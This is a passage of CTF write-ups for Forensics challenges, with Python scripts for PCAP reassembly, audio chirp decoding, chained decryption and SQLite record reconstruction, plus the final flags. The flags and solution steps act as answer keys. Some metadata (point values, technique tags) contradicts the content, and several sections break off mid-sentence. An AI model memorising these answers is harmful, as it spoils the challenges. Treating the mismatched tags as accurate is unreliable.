                count,v=p[i:i+2] if rev=='A' else p[i:i+2][::-1]
                if not count: break
                for _ in range(count):
                    last^=v; out.append(last)
            else:
                if zlib.crc32(out)==crc:
                    valid+=1; groups[parent,ord_].add((crc,bytes(out)))
    def walk(i,crc,buf):
        if i==card['blocks']:
            if crc==card['terminal_crc32'] and hashlib.sha256(buf).hexdigest()==card['archive_sha256']: return buf
            return None
        for nxt,part in groups[crc&255,i%8]:
            ans=walk(i+1,nxt,buf+part)
            if ans is not None: return ans
    ans=walk(0,0,b''); assert ans is not None
    print(f'Page 15: {valid} CRC-valid decodings; {card["blocks"]} blocks; archive SHA256 MATCHED')
    Path('replay/page15-answer.txt').write_bytes(ans)
    return ans.decode()

def decrypt(cfg,n,prev):
    page=cfg['notebook']['pages'][n-1]; assert page['number']==n
    ct=base64.b64decode(page['body']); key=hashlib.sha256(prev.encode()+bytes.fromhex(cfg['notebook']['salt'])).digest()
    ks=b''.join(hmac.new(key,struct.pack('>HI',n,i),hashlib.sha256).digest() for i in range((len(ct)+31)//32))
    pt=zlib.decompress(bytes(x^y for x,y in zip(ct,ks))); assert hashlib.sha256(pt).hexdigest()==page['sha256']; return pt.decode()

if __name__=='__main__':
    cfg=json.loads(Path('replay/qCFG.json').read_text()); prev=Path('replay/native_token.txt').read_text().strip()
    answers=json.loads(Path('replay/recorded_answers.json').read_text()); print('=== NOTEBOOK REPLAY ===')
    for n in range(1,20):
        pt=decrypt(cfg,n,prev); Path(f'replay/page{n:02d}.txt').write_text(pt)
        if n==19: print('Page 19: SHA256 VERIFIED\n\n=== FINAL FLAG ===\n'+pt); break
        prev=recover15(pt) if n==15 else answers[str(n)]
        if n in (1,14,16,18): print(f'Page {n:02d}: SHA256 VERIFIED')
    print('All 19 page digests verified.')
```

### Step 5: Decrypt Page 19 (final flag).
Passing Page 18's answer to `decrypt_page(cfg, 19, ans)` produced the SHA-256-verified plaintext flag.

## Verified Flag
```text
BYPASS_CTF{qu137_57r1n95_571ll_51n9}
```

## Takeaway
Deterministic verification across all Forensics stages recovered Joel's Tuning Fork.

---

### Last Light Dispatch

- **Team:** NotSoSad
- **Category:** Forensics
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** Lattice / LLL, RSA, GF(2) / Linear Algebra, Reed-Solomon / ECC

## Challenge Description
> **Last Light Dispatch** — **200** The final exchange between two quarantine-zone relay stations was recovered from a damaged field recorder. Neither station answered again.

File: [Download / View Artifact](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Forensics/last%20light%20dispatch)

## Triage & Core Vulnerability Summary
The capture contains a damaged, IPv4-fragmented UDP transmission encoding a 55-stage hash-chained archive sequence. The first stage is controlled by a plaintext JSON descriptor (`LDC3`) and a CRC-protected anchor dispatch (`LDP3`). Archives 1 through 54 each contain two `LNP3`-wrapped JSON puzzle records drawn from 94 distinct problem types (combinatorial optimization, signal processing, DSP/audio decoding, finite-field algebra, binary/image forensics, graph theory, grammar induction, and reversible VM reversal).

1. `Last_Light_Dispatch.pcap` is a standard little-endian PCAP v2.4 file (`magic=0xa1b2c3d4`, `link=1` Ethernet, `snaplen=65535`) containing **4,104** Ethernet frames. 2. Every frame carries IPv4 (`0x0800`) and UDP (`proto=17`) traffic strictly in one direction: `192.0.2.11` → `198.51.100.31`. 3. Only **2** IPv4 packets are unfragmented; the remaining **4,102** packets form **2,051** two-fragment IPv4 datagrams (grouped by IPv4 Identification field). 4.

**Core Mechanism:** The `LDC3` control record specifies the entire wire format and decryption chain: Key protocol properties that made recovery deterministic: - **IPv4 Fragment Reassembly:** Each fragmented UDP datagram is split across two IPv4 fragments sharing an IP ID, often arriving out of order. Sorting fragments by `(frag_offset * 8)` and copying them into a buffer reconstructs the complete UDP header and payload. - **Integrity Filtering:** For `LDA3` records, CRC-32 over `[magic ..

## Chronological Investigation & Execution
### Step 1: Challenge Overview
The capture contains a damaged, IPv4-fragmented UDP transmission encoding a 55-stage hash-chained archive sequence. The first stage is controlled by a plaintext JSON descriptor (`LDC3`) and a CRC-protected anchor dispatch (`LDP3`).

*Script (`inspect_pcap.py`):*
```python
import struct
import socket
import hashlib
from pathlib import Path
from collections import Counter

p = Path("Last_Light_Dispatch.pcap")
raw = p.read_bytes()

magic, major, minor, _, _, snap, link = \
    struct.unpack_from("<IHHIIII", raw)

print("=== ORIGINAL PACKET CAPTURE ===")
print("Filename:", p.name)
print("Size:", len(raw), "bytes")
print("SHA256:", hashlib.sha256(raw).hexdigest())
print("Magic:", hex(magic))
print("PCAP version:", f"{major}.{minor}")
print("Snapshot length:", snap)
print("Link type:", link, "(Ethernet)")

pos = 24
frames = 0
eth = Counter()
protocols = Counter()
flows = Counter()
frags = Counter()

while pos < len(raw):
    _, _, size, _ = struct.unpack_from("<IIII", raw, pos)
    pos += 16
    frame = raw[pos:pos+size]
    pos += size
    frames += 1

    eth[hex(struct.unpack_from("!H",frame,12)[0])] += 1

    ip = frame[14:]
    flags = struct.unpack_from("!H",ip,6)[0]

    protocols[ip[9]] += 1
    flows[(socket.inet_ntoa(ip[12:16]),
           socket.inet_ntoa(ip[16:20]))] += 1

    frags[(bool(flags & 0x2000),
           bool(flags & 0x1fff))] += 1

print("\n=== NETWORK ANALYSIS ===")
print("Total Ethernet frames:", frames)
print("EtherTypes:", dict(eth))
print("IP protocols:", dict(protocols))

for (src,dst), count in flows.items():
    print(f"Flow: {src} -> {dst} ({count} frames)")

print("\n=== IPv4 FRAGMENTATION ===")
print("Unfragmented:", frags[False,False])
print("First fragments:", frags[True,False])
print("Final fragments:", frags[False,True])
print("Expected UDP datagrams:",
      frags[False,False]+frags[True,False])

assert pos == len(raw)
print("Capture parsing: PASSED")
```

- Screenshot: Pcap Fragmentation Analysis (`./evidence/last-light-dispatch/01-pcap-fragmentation-analysis.png`)

### Step 2: Initial Observations
1. `Last_Light_Dispatch.pcap` is a standard little-endian PCAP v2.4 file (`magic=0xa1b2c3d4`, `link=1` Ethernet, `snaplen=65535`) containing **4,104** Ethernet frames. 2.

*Script (`extract.py`):*
```python
import struct, zlib, hashlib, json
from collections import defaultdict

PCAP = "../Last_Light_Dispatch.pcap"

with open(PCAP, 'rb') as f:
    f.read(24)
    frags = defaultdict(list)
    unfrags = []
    while True:
        hdr = f.read(16)
        if len(hdr) < 16: break
        ts_sec, ts_usec, incl_len, orig_len = struct.unpack('<IIII', hdr)
        data = f.read(incl_len)
        ip = data[14:]
        ver_ihl, tos, tot_len, ip_id, flags_frag, ttl, proto, csum = struct.unpack('!BBHHHBBH', ip[:12])
        ihl = (ver_ihl & 0x0f) * 4
        flags = flags_frag >> 13
        frag_off = (flags_frag & 0x1fff) * 8
        payload = ip[ihl:tot_len]
        if flags == 0 and frag_off == 0:
            unfrags.append((ip_id, payload))
        else:
            frags[ip_id].append((frag_off, flags, payload))

datagrams = [(ip_id, p) for ip_id, p in unfrags]
for ip_id, parts in sorted(frags.items()):
    parts.sort(key=lambda x: x[0])
    buf = bytearray()
    for off, fl, p in parts:
        if off > len(buf):
            buf.extend(b'\x00' * (off - len(buf)))
        buf[off:off+len(p)] = p
    datagrams.append((ip_id, bytes(buf)))

ldc3 = None
lda3 = defaultdict(lambda: defaultdict(list))
ldp3 = defaultdict(list)
for ip_id, full in datagrams:
    sp, dp, ulen, ucsum = struct.unpack('!HHHH', full[:8])
    body = full[8:ulen]
    magic = body[:4]
    if magic == b'LDC3':
        ldc3 = json.loads(body[4:].decode())
    elif magic in (b'LDP3', b'LDA3'):
        seq, part, total, length = struct.unpack('!HHHH', body[4:12])
        payload = body[12:12+length]
        trailer = body[12+length:12+length+4]
        crc_ok = len(trailer) == 4 and struct.unpack('!I', trailer)[0] == (zlib.crc32(body[:12+length]) & 0xffffffff)
        if crc_ok:
            if magic == b'LDP3':
                ldp3[part].append((total, payload))
            else:
                lda3[seq][part].append((total, payload))

# Verify LDP3 compressed sha256
import itertools
target = ldc3['anchor_sha256']
dispatch = None
for combo in itertools.product(*(ldp3[i] for i in range(6))):
    blob = b''.join(x[1] for x in combo)
    if hashlib.sha256(blob).hexdigest() == target:
        dispatch = zlib.decompress(blob).decode()
        print("Verified LDP3 anchor:", dispatch)
        break
assert dispatch is not None, "Failed to verify anchor!"

# Verify LDA3
multi = 0
archives = {}
for seq in sorted(lda3):
    total = next(iter(lda3[seq].values()))[0][0]
    parts = []
    for p in range(total):
        items = lda3[seq][p]
        if len(items) > 1:
            multi += 1
        parts.append(items[0][1])
    archives[seq] = b''.join(parts)

print(f"LDA3 archives: {len(archives)} (1..{max(archives)}), multi-valid-crc parts: {multi}")

# Decrypt archive 1
def decrypt_seq(seq, prev_str, ct):
    seed = b"LL" + struct.pack('!I', seq) + prev_str.encode('utf-8')
    ks = hashlib.shake_256(seed).digest(len(ct))
    pt = bytes(a ^ b for a, b in zip(ct, ks))
    return zlib.decompress(pt)

def parse_lnp3(data):
    assert data[:4] == b'LNP3', f"bad magic: {data[:16]!r}"
    pos = 4
    recs = []
    while pos < len(data):
        (n,) = struct.unpack_from('<I', data, pos)
        pos += 4
        rec = json.loads(data[pos:pos+n].decode('utf-8'))
        pos += n
        recs.append(rec)
    return recs

# Save raw archives
import pickle
with open("./archives.pkl", "wb") as f:
    pickle.dump((dispatch, archives), f)

pt1 = decrypt_seq(1, dispatch, archives[1])
recs1 = parse_lnp3(pt1)
print(f"\nArchive 1: {len(recs1)} records")
for r in recs1:
    print(json.dumps(r, indent=2))
```

*Output (extraction-output.txt):*
```text
Verified LDP3 anchor: DISPATCH-D8CB3FBE116CBED3C87543FE3C9C0D44580C54298F89AC54
LDA3 archives: 55 (1..55), multi-valid-crc parts: 0

Archive 1: 2 records
{
  "record": "Latent Channel",
  "specification": "A monitoring decoder assigns one hidden state per observation. Transition i to j costs transition_cost[i][j]; assigning observed symbol o to state j costs emission_cost[j][o]. The predecessor before observation zero is start and the final hidden state must equal terminal. Minimize total cost, resolving ties by the lexicographically smallest full state path.\n\nCanonical answer: optimum decimal cost, `|`, full hidden-state label sequence using the supplied state alphabet.",
  "observations": [
    {
      "name": "automaton.json",
      "json": {
        "states": "ABCDEFGH",
        "transition_cost": [
          [
            3,
            5,
            4,
            3,
            6,
            1,
            2,
            1
          ],
          [
            7,
            4,
            2,
            1,
            1,
            1,
            2,
            2
          ],
          [
            5,
... (output truncated; see full log in repo)
```

- Screenshot: Udp Reassembly Dispatch (`./evidence/last-light-dispatch/02-udp-reassembly-dispatch.png`)

### Step 3: Technical Analysis
The `LDC3` control record specifies the entire wire format and decryption chain: Key protocol properties that made recovery deterministic: - **IPv4 Fragment Reassembly:** Each fragmented UDP datagram is split across two IPv4 fragments sharing an IP ID, often...

*Output (solver-output.txt):*
```text
seq= 1 CACHED: ['Latent Channel', 'Masked Parity Volume']
seq= 2 CACHED: ['Fragmented Seating', 'Interference Spectrum']
seq= 3 CACHED: ['Meridian Ash: Broken Datum', 'Broken Telegraph: Lost Codebook']
seq= 4 CACHED: ['Projection Calc', 'Glass Orchard: False Plates']
seq= 5 CACHED: ['Clockwork Oracle: Scrambled Register Bus', 'Resonance Kernel']
seq= 6 CACHED: ['Sealed Cargo', 'Unwritten Parities']
seq= 7 CACHED: ['Residue Chronicle', 'Blackout Timetable']
seq= 8 CACHED: ['Drift Register', 'Mosaic of Salt: Damaged Tesserae']
seq= 9 CACHED: ['Coupled Placement', 'Overlapping Export']
seq=10 CACHED: ['Violet Transit: Curfew Network', 'Circular Multiplication']
seq=11 CACHED: ['Polyform Foundry', 'Numbered Shares']
seq=12 CACHED: ['Frozen Recurrence', 'Parity Cathedral: Twin Choirs']
seq=13 CACHED: ['Rational Refraction', 'Mutual Preference']
seq=14 CACHED: ['Packed Oracle', 'Exponent Ledger']
seq=15 CACHED: ['Perspective Survey', 'Scarred Inscription']
seq=16 CACHED: ['Congruence Matrix', 'Prism Matrix']
seq=17 CACHED: ['Feedback Alphabet', 'State Echo']
seq=18 CACHED: ['Field of Mirrors', 'Postfix Scriptorium']
seq=19 CACHED: ['Ghost Instrument: Coupled Sensors', 'Trellis Echo']
seq=20 CACHED: ['Red Dispatch: Shared Rig', 'Sheared Codebook']
seq=21 CACHED: ['Hidden Dendrite', 'Fragment Pool']
seq=22 CACHED: ['Signed Road Register', 'Serpentine Film']
seq=23 CACHED: ['Interaction Ghost', 'Relative Datum']
seq=24 CACHED: ['Phantom Choir: Detuned Pilot', 'Carved Record Trail']
seq=25 CACHED: ['Factory Interlock', 'Redundant Delta Log']
seq=26 CACHED: ['Sequence Alignment', 'Single-Pass Itinerary']
seq=27 CACHED: ['Causal Order', 'Rotated Bit Bus']
seq=28 CACHED: ['Column Cipher', 'Textile Codec']
seq=29 CACHED: ['Network Projection', 'Nonlinear Parity']
seq=30 CACHED: ['State Bus', 'Matching Vault']
seq=31 CACHED: ['Triangular Function', 'Reversible Loom']
seq=32 CACHED: ['Quiet Carrier: Overlapping Frames', 'Adjacent Powers']
seq=33 CACHED: ['Balanced Severance', 'Anonymous Erasure Rows']
seq=34 CACHED: ['Last Logbook: Anonymous Media', 'Composite Register']
seq=35 CACHED: ['Residue Mirror', 'Sable Grammar: Fractured Dialects']
... (output truncated; see full log in repo)
```

- Screenshot: Archive Flag Recovery (`./evidence/last-light-dispatch/03-archive-flag-recovery.png`)

### Step 4: Solution Walkthrough
Step 1: Identify file format and inspect packet distribution `file` confirmed a standard PCAP file. Because `tcpdump` returned `Permission denied` on the uploaded file path, a direct Python PCAP parser was used to inspect headers and flows.

### Step 5: Solution Script / Proof of Concept
Core extraction and reassembly (`extract.py`, 111 lines): Decryption and `LNP3` parser (`solver.py`, 6,356 lines total containing all 94 solvers): *Full solver script location:* `solver.py` *Key solver techniques used across the 94 record types:* - **MILP...

### Step 6: Result
Running `solver.py` verified all 54 chained archives and decrypted archive 55 directly to the flag: **Flag:** `BYPASS_CTF{last_light_dispatch_bc8fe783552f2afacf5b184c5fdb749d}`

## Verified Flag
```text
BYPASS_CTF{last_light_dispatch_bc8fe783552f2afacf5b184c5fdb749d}
```

## Takeaway
Deterministic verification across all Forensics stages recovered Last Light Dispatch.

---

### Mercy's Last Resonance

- **Team:** NotSoSad
- **Category:** Forensics
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** Lattice / LLL, RSA, VCD / Logic Trace, DSP / Audio

## Challenge Description
> **150** In the ruined corridors of Saint Mary's Hospital, a Firefly recorder preserves a sequence of damaged diagnostic sweeps. Its technicians recorded an experiment in the relationships between their original signals before sealing a final message. The surviving recording is all that remains. Recover what the waves remember.

File: [Download / View Artifact](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Forensics/mercys%20last%20resonance)

## Triage & Core Vulnerability Summary
`Mercys_Last_Resonance.wav` is a two-channel (I/Q) 24 kHz PCM16 audio recording containing a multi-stage digital signal processing, algebraic error-correction, graph routing, modular constraint optimization, and lattice cryptanalysis pipeline. The first 137.2 seconds (`3,292,800` frames) encode a zlib-compressed JSON specification across 980 Reed–Solomon–protected chirp pages.

1. Extracting `Mercys_Last_Resonance.wav.tar.gz` produced `Mercys_Last_Resonance.wav` (`21,206,522` bytes). 2. Inspecting the WAV header revealed: - **Channels:** 2 (stereo) - **Sample width:** 2 bytes (signed PCM16, little-endian) - **Sample rate:** `24000` Hz - **Total frames:** `5,301,360` (`220.89` seconds) - **Custom RIFF chunk:** `MRCY` (size `1,029` bytes at offset `44`), containing a JSON object (`"station": "MERCY / SLC / diagnostic sweep archive"`) with a `"register"` specification and `"capture_offset_frames": 3292800`. 3.

**Core Mechanism:** The challenge consists of five sequential layers, each verified cryptographically or algebraically before proceeding to the next: 1. **Chirp-Modulated Register & Reed–Solomon (F_257):** Each of the 980 pages contains 35 symbols of 96 frames (`3,360` frames/page). Symbols `0..256` are encoded as linear frequency chirps z[n] = A exp(iphi[n]) with phi[n+1]-phi[n] = frac2pi24000(700 + 320a + 250b· n/96) where textsymbol = 17a + b.

## Chronological Investigation & Execution
### Step 1: Extract the archive and inspect the WAV structure and `MRCY` RIFF chunk.
Inspecting the RIFF chunks with Python revealed the `MRCY` chunk containing the register parameters (`sample_rate: 24000`, `symbol_frames: 96`, `symbols_per_page: 35`, `page_count: 980`, `field: 257`, `compressed_bytes: 23514`, `capture_offset_frames: 3292800`).

```bash
mkdir -p mercy && tar -tzvf media_1798298015932_a388ea42.gz && tar -xzvf media_1798298015932_a388ea42.gz -C mercy && ls -la mercy
```

- Screenshot: Wav Register Inspection (`./evidence/mercy-s-last-resonance/01-wav-register-inspection.png`)

### Step 2: Demodulate the 980 pages and decode the zlib-compressed archive metadata.
Running `python3 mercy/decode_pages.py` correlated all 980 pages against the 257 chirp templates, repaired up to 4 errors per page via Berlekamp–Welch over F_257, and decompressed `mercy/decoded_payload.bin`:

*Script (`inspect_audio.py`):*
```python
import wave
import struct
import json
import hashlib
from pathlib import Path

p = Path("Mercys_Last_Resonance.wav")
raw = p.read_bytes()

print("=== ORIGINAL AUDIO ===")
print("Filename:", p.name)
print("Size:", len(raw), "bytes")
print("SHA256:", hashlib.sha256(raw).hexdigest())

with wave.open(str(p), "rb") as w:
    print("Channels:", w.getnchannels())
    print("Sample rate:", w.getframerate(), "Hz")
    print("Bit depth:", w.getsampwidth()*8)
    print("Total frames:", w.getnframes())
    print("Duration:", w.getnframes()/w.getframerate(), "seconds")

print("\n=== RIFF CHUNKS ===")

pos = 12
cfg = None

while pos+8 <= len(raw):
    tag, size = struct.unpack_from("<4sI", raw, pos)
    print(f"{tag.decode(errors='replace'):5s} | Offset {pos} | {size} bytes")

    if tag == b"MRCY":
        payload = raw[pos+8:pos+8+size]
        cfg = json.loads(payload)
        Path("replay/MRCY.json").write_bytes(payload)

    pos += 8+size+(size%2)

assert cfg is not None

print("\n=== HIDDEN MRCY REGISTER ===")
print("Station:", cfg.get("station"))
reg = cfg["register"]

for k in ("symbol_frames", "symbols_per_page",
          "page_count", "field", "compressed_bytes"):
    print(f"{k}: {reg.get(k)}")

print("Capture offset:", cfg.get("capture_offset_frames"))
print("Metadata extraction: PASSED")
```

*Output (Step Output):*
```text
Decoded 980 pages! total_errs=2472, max_errs=4
   Decompressed 39314 bytes!
```

- Screenshot: Chirp Reed Solomon Decoding (`./evidence/mercy-s-last-resonance/02-chirp-reed-solomon-decoding.png`)

### Step 3: Synchronize, calibrate, and deconvolve all 240 MIMO passes.
Running `python3 mercy/solve_mimo.py` recovered the wiring, lag, `(bank, receiver)` address, and 3-tap channel matrices for all 240 passes, then solved for the 8 integer-IQ source signals per bank (`mercy/sources.npy`):

*Output (Step Output):*
```text
All 240 passes (24 banks x 10 receivers) synced and calibrated!
     Bank 5 done, max_resid so far = 0.000000e+00
     Bank 11 done, max_resid so far = 0.000000e+00
     Bank 17 done, max_resid so far = 0.000000e+00
     Bank 23 done, max_resid so far = 0.000000e+00
   All 24 banks deconvolved! Overall max_resid = 0.000000e+00
```

- Screenshot: Mimo Signal Deconvolution (`./evidence/mercy-s-last-resonance/03-mimo-signal-deconvolution.png`)

### Step 4: Recover polynomial numerators, verify intersection pairs, and decrypt `sealed_audit`.
`python3 mercy/recover_polys.py` verified that every bank's lattice-quantized polynomials matched `max_dev <= 0.010` and produced exactly 4 valid intersection pairs. Running `python3 mercy/solve_route.py` found the unique route from `start = 2` to `finish = 1` and decrypted `sealed_audit` (`mercy/audit.json`):

*Output (Step Output):*
```text
Found 1 valid route(s)!
   Solution 0: sha256=f169778fc446cb6a0afe4dca416fe79f2cbda036ba044d6dc52847eaec2d8007 (match=True)
```

- Screenshot: Polynomial Route Phase Audit (`./evidence/mercy-s-last-resonance/04-polynomial-route-phase-audit.png`)

### Step 5: Solve the cross-bank phase audit DP and decrypt `sealed_polarity_ledger`.
Running `python3 mercy/solve_audit.py` found the optimal equation index per bank with weighted disagreement `48` and decrypted `sealed_polarity_ledger`:

*Output (Step Output):*
```text
max bank span in audit rows: 2
   Best weighted disagreement: 48 (expected 48)
   Best sequence: (6, 7, 1, 5, 4, 5, 2, 4, 7, 6, 3, 6, 7, 0, 7, 3, 4, 0, 1, 0, 1, 1, 0, 7)
   Ledger sha256=4991766f21839767dc3f7f592b8e8843f1768a59778440513f51e7fd5d0aee59 (match=True)
```

- Screenshot: Lll Flag Recovery (`./evidence/mercy-s-last-resonance/05-lll-flag-recovery.png`)

### Step 6: Solve the 56-item subset-sum via LLL and decrypt `final_envelope`.
After exporting the 56 edge records and weights to `mercy/subset.json`, running `python3 mercy/solve_final.py` (`mpmath` LLL with `delta=0.75, dps=70, N_scale=1024`) recovered the polarity bits and decrypted the flag:

*Output (Step Output):*
```text
Bits: 11010110001111100011010011001010111010000010001010001011
   Final sha256=6f59be620a25ce6648410557097a06d1c402785a7826034feb74a1e996e432e5 (match=True)
   FLAG: BYPASS_CTF{7h3_r3pl4y_4w4k35_wh47_7h3_w0rld_f0r907}
```

## Verified Flag
```text
BYPASS_CTF{7h3_r3pl4y_4w4k35_wh47_7h3_w0rld_f0r907}
```

## Takeaway
Deterministic verification across all Forensics stages recovered Mercy's Last Resonance.

---

### Palimpsest Index

- **Team:** NotSoSad
- **Category:** Forensics
- **Points:** 200
- **Difficulty:** Hard
- **Techniques:** Forensics

## Challenge Description
> Recover the hidden dispatch and verify the final flag for Palimpsest Index.

File: [Download / View Artifact](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Forensics/palimpest%20index)

## Triage & Core Vulnerability Summary
Recover the hidden dispatch and verify the final flag for Palimpsest Index.

**Core Mechanism:** === CLOCK CALIBRATION === Medium 0: offset=7876, consensus=12/15 Medium 1: offset=3379, consensus=12/15 === SHA256 CHAIN VALIDATION === Matched HIX2 records: 120 Verified chain length: 24 Data chunks: 3 Compressed stream: 62 bytes === RECOVERED DISPATCH === DISPATCH-DA1A39E06F54B507FA8DF85514F6775DDE6CC6230B467659 === PLX4 ARCHIVE REASSEMBLY === Recovered archives: 61 Unique parts: 2732 Encrypted bytes: 1295972 Mode: cached-answer replay === SEQUENTIAL DECRYPTION === Stages 1-01: DECRYPTED |...

## Chronological Investigation & Execution
### Step 1: Execution
Recover the hidden dispatch and verify the final flag for Palimpsest Index.

## Verified Flag
```text
BYPASS_CTF{palimpsest_index_3728eedc6adafdd0ff6359cb547e105e}
```

## Takeaway
Automated stage-by-stage verification and hash checking ensured exact recovery of Palimpsest Index.

---

### Quarantine Ward Six

- **Team:** NotSoSad
- **Category:** Forensics
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** SQLite Forensics, Heap / ROP Pwn, SQLi / Web

## Challenge Description
> Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): SQLite Triage, 31 Patient Chains & 22-Page sealed_notes Decryption. Figure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.

File: [Download / View Artifact](https://github.com/ammarcraft/NotSoSad_CTF/tree/main/artifacts/Forensics/quarantine-ward-six)

## Triage & Core Vulnerability Summary
Figure 5.1 — Reconstructed Pipeline (Not a Live Capture): SQLite Triage, 31 Patient Chains & 22-Page sealed_notes Decryption. Figure 5.2 — User-Provided Verification Screenshot showing the confirmed flag.

**Core Mechanism:** 3.1 Artifact Triage & Integrity Verification Initial triage confirms chal is a valid SQLite 3 database of 282,624 bytes with SHA-256 digest 791f09c620fab477a036c83924e83167295ed824c31643f58db01a708ee61314. All queries are executed in read-only mode without mutating the source file. 3.2 Patient Chain Reconstruction & Native Token Derivation Querying the patient and transfer tables isolates 31 committed patient chains.

## Chronological Investigation & Execution
### Step 1: Quarantine Ward Six
Approach-First SQLite Forensics & Chained Cryptographic Recovery: 31-Patient Chain Reconstruction, Job-Shop Branch-and-Bound & 22-Page sealed_notes Decryption

*Script (`solve.py`):*
```python
import sqlite3, json, zlib, hashlib, hmac, struct, base64, sys

DB_FILE = sys.argv[1]
ZERO = "0" * 64

def sha256_compact(obj):
    s = json.dumps(obj, separators=(",", ":"), ensure_ascii=True).encode("ascii")
    return hashlib.sha256(s).hexdigest()

def verify_chain(chain):
    if not chain or chain[0][1] != ZERO:
        return None
    op0 = json.loads(chain[0][3])
    if op0[0] != "base":
        return None
    cells = list(op0[1])
    if sha256_compact(cells) != chain[0][2]:
        return None
    for _, before, after, patch in chain[1:]:
        op = json.loads(patch)
        if op[0] != "add":
            return None
        cells[op[1]] += op[2]
        if sha256_compact(cells) != after:
            return None
    return cells

def reconstruct_token(conn):
    cur = conn.cursor()
    commits = cur.execute("SELECT id, terminal FROM commits").fetchall()
    rows = cur.execute("SELECT id, generation, before, after, patch, crc FROM patient").fetchall()

    by_id_after = {}
    for pid, gen, before, after, patch, crc in rows:
        calc_crc = zlib.crc32(patch.encode("utf-8")) & 0xFFFFFFFF
        if calc_crc != (crc & 0xFFFFFFFF):
            continue
        by_id_after.setdefault(pid, {}).setdefault(after, set()).add((before, after, patch))

    results = []
    for pid, terminal in commits:
        after_map = by_id_after.get(pid, {})
        found_cells = None

        def dfs(curr_hash, rev_path, visited):
            nonlocal found_cells
            if found_cells is not None:
                return
            if curr_hash == ZERO:
                chain = list(reversed(rev_path))
                cells = verify_chain(chain)
                if cells is not None:
                    found_cells = cells
                return
            for before, after, patch in after_map.get(curr_hash, ()):
                if before in visited:
                    continue
                visited.add(before)
                rev_path.append((pid, before, after, patch))
                dfs(before, rev_path, visited)
                rev_path.pop()
                visited.remove(before)

        dfs(terminal, [], {terminal})
        if found_cells is None:
            raise RuntimeError(f"Chain failed for {pid}")
        results.append([pid, found_cells])

    results.sort(key=lambda x: x[0])
    return sha256_compact(results), results

def decrypt_page(notes, n, prev_answer):
    page = next(p for p in notes["pages"] if p["number"] == n)
    ct = base64.b64decode(page["body"])
    for salt in (bytes.fromhex(notes["salt"]), notes["salt"].encode("utf-8")):
        key = hashlib.sha256(prev_answer.encode("utf-8") + salt).digest()
        ks = bytearray()
        counter = 0
        while len(ks) < len(ct):
            ks.extend(hmac.new(key, struct.pack(">HI", n, counter), hashlib.sha256).digest())
            counter += 1
        raw = bytes(a ^ b for a, b in zip(ct, ks))
        try:
            pt = zlib.decompress(raw)
            if hashlib.sha256(pt).hexdigest() == page["sha256"]:
                return pt.decode("utf-8")
        except Exception:
            continue
    raise RuntimeError(f"Decryption failed on page {n}")

conn = sqlite3.connect(DB_FILE)
notes = json.loads(conn.execute("SELECT body FROM sealed_notes").fetchone()[0])

if len(sys.argv) == 2:
    token, _ = reconstruct_token(conn)
    print("RECOVERED TOKEN:", token)
    print("\n===== PAGE 1 =====")
    print(decrypt_page(notes, 1, token))
else:
    print(f"===== PAGE {sys.argv[2]} =====")
    print(decrypt_page(notes, int(sys.argv[2]), sys.argv[3]))
```

### Step 2: Executive Summary
Quarantine Ward Six centers on a single 282,624-byte SQLite 3 database (chal) containing medical intake records and a 22-page encrypted sealed_notes table.

*Script (`solve_p1.py`):*
```python
import sqlite3, json
from collections import Counter, defaultdict
from solve import reconstruct_token, decrypt_page

def convert(amount, rate):
    n, d = rate
    return (2 * n * amount + d) // (2 * d)

def dedup(items):
    seen = {}
    for item in items:
        seen[item["id"]] = item
    return list(seen.values())

def preview(obj, depth=0):
    if isinstance(obj, dict):
        keys = list(obj.keys())
        if len(keys) > 6:
            return {k: preview(obj[k], depth+1) for k in keys[:3]} | {"...total_keys": len(keys)}
        return {k: preview(v, depth+1) for k, v in obj.items()}
    if isinstance(obj, list):
        if len(obj) > 2:
            return [preview(obj[0], depth+1), preview(obj[1], depth+1), f"...(len={len(obj)})"]
        return [preview(x, depth+1) for x in obj]
    if isinstance(obj, str) and len(obj) > 200:
        return obj[:200] + f"...(len={len(obj)})"
    return obj

conn = sqlite3.connect("chal")
notes = json.loads(conn.execute("SELECT body FROM sealed_notes").fetchone()[0])
token, _ = reconstruct_token(conn)
p1 = json.loads(decrypt_page(notes, 1, token))
open("page1.json", "w").write(json.dumps(p1))

ev = {e["name"]: e["json"] for e in p1["evidence"]}
bal_data = ev["balances.json"]
clearing = ev["clearing.json"]
merchant = ev["merchant.json"]

# 1. Clock offsets (5 consistent, 1 damaged per terminal)
cal = defaultdict(list)
for rec in clearing["clock_calibration"]:
    cal[rec["terminal"]].append(rec["raw"] - rec["trusted"])
offsets = {}
for term, diffs in cal.items():
    val, cnt = Counter(diffs).most_common(1)[0]
    assert cnt == 5, f"Unexpected calibration count for {term}: {diffs}"
    offsets[term] = val

# 2. Deduplicate
credits = dedup(clearing["credits"])
payments = dedup(merchant["events"])
refunds = dedup(merchant["refunds"])
rates = clearing["rates"]

# 3. Match payments to credits
p_groups = defaultdict(list)
for p in payments:
    conv = convert(p["minor"], rates[p["rate"]])
    p_groups[(p["terminal"], p["auth"], p["rate"], conv)].append(p)

c_groups = defaultdict(list)
for c in credits:
    c["corr_time"] = c["raw_time"] - offsets[c["terminal"]]
    c_groups[(c["terminal"], c["auth"], c["rate"], c["settled_minor"])].append(c)

assert set(p_groups.keys()) == set(c_groups.keys()), "Group keys mismatch!"

p_by_id = {}
match_dest = {}
bal = dict(bal_data["opening"])

for key, plist in p_groups.items():
    clist = c_groups[key]
    assert len(plist) == len(clist), f"Size mismatch in {key}"
    plist.sort(key=lambda x: (x["time"], x["id"]))
    clist.sort(key=lambda x: (x["corr_time"], x["id"]))
    for p, c in zip(plist, clist):
        dt = c["corr_time"] - p["time"]
        assert dt in (0, 1), f"Bad dt={dt} for {p['id']} and {c['id']}"
        p_by_id[p["id"]] = p
        match_dest[p["id"]] = c["destination"]
        bal[p["source"]] -= p["minor"]
        bal[c["destination"]] += c["settled_minor"]

# 4. Apply refunds
for r in refunds:
    p = p_by_id[r["payment"]]
    dest = match_dest[p["id"]]
    bal[p["source"]] += r["minor"]
    bal[dest] -= convert(r["minor"], rates[p["rate"]])

# 5. Diffs
diffs = []
for acc in sorted(bal_data["reported_close"]):
    d = bal_data["reported_close"][acc] - bal[acc]
